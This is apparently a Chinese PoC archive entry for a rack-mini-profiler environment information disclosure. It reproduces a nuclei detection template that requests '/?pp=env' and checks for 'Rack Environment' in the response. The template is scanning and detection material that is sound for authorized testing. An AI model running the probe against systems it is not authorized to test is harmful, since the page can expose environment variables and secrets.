---
title: 'rack-mini-profiler: rack-mini-profiler - Environment Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: rack-mini-profiler
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/rack-mini-profiler.yaml
biupoc_url: https://poc.biu.life/ti/DYMzAnGSElUm7sUxmwpsD-e5NPDVWHuzWW6BXDast3IhNm5DwkOqLPot0iV-p7htxjO62PKZUAdQm_Nptb9OVkPUYZxcyVt_aX1taIZc-DXmcQIF
references:
- https://www.acunetix.com/vulnerabilities/web/rack-mini-profiler-environment-variables-disclosure/
- https://beaglesecurity.com/blog/vulnerability/rack-mini-profiler-environment-information-disclosure.html
- https://security.snyk.io/vuln/SNYK-RUBY-RACKMINIPROFILER-20267
- https://rubysec.com/advisories/CVE-2016-4442/
- https://www.jasono.io/leaking-secrets-in-web-applications/
- https://github.com/MiniProfiler/rack-mini-profiler
---

# rack-mini-profiler: rack-mini-profiler - Environment Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DYMzAnGSElUm7sUxmwpsD-e5NPDVWHuzWW6BXDast3IhNm5DwkOqLPot0iV-p7htxjO62PKZUAdQm_Nptb9OVkPUYZxcyVt_aX1taIZc-DXmcQIF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：rack-mini-profiler
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

rack-mini-profiler is prone to environmental information disclosure which could help an attacker formulate additional attacks.

## PoC

```yaml
id: rack-mini-profiler

info:
  name: rack-mini-profiler - Environment Information Disclosure
  author: vzamanillo
  severity: high
  description: rack-mini-profiler is prone to environmental information disclosure which could help an attacker formulate additional attacks.
  metadata:
    max-request: 1
  tags: config,debug,rails,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?pp=env"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Rack Environment"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220223820f9e8c9cf348101d8fc81414bef85889ba47a0f959235304fe15cf8a3fa022100c66fba4a071c53e12208acc22dd04fbe2a76bc7a62910bd3da7337fce5729daf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rack-mini-profiler-rack-mini-profiler-environment-information-disclosure.yaml`](../../pocs/2025/2025_rack-mini-profiler-rack-mini-profiler-environment-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/rack-mini-profiler.yaml
- https://www.acunetix.com/vulnerabilities/web/rack-mini-profiler-environment-variables-disclosure/
- https://beaglesecurity.com/blog/vulnerability/rack-mini-profiler-environment-information-disclosure.html
- https://security.snyk.io/vuln/SNYK-RUBY-RACKMINIPROFILER-20267
- https://rubysec.com/advisories/CVE-2016-4442/
- https://www.jasono.io/leaking-secrets-in-web-applications/
- https://github.com/MiniProfiler/rack-mini-profiler
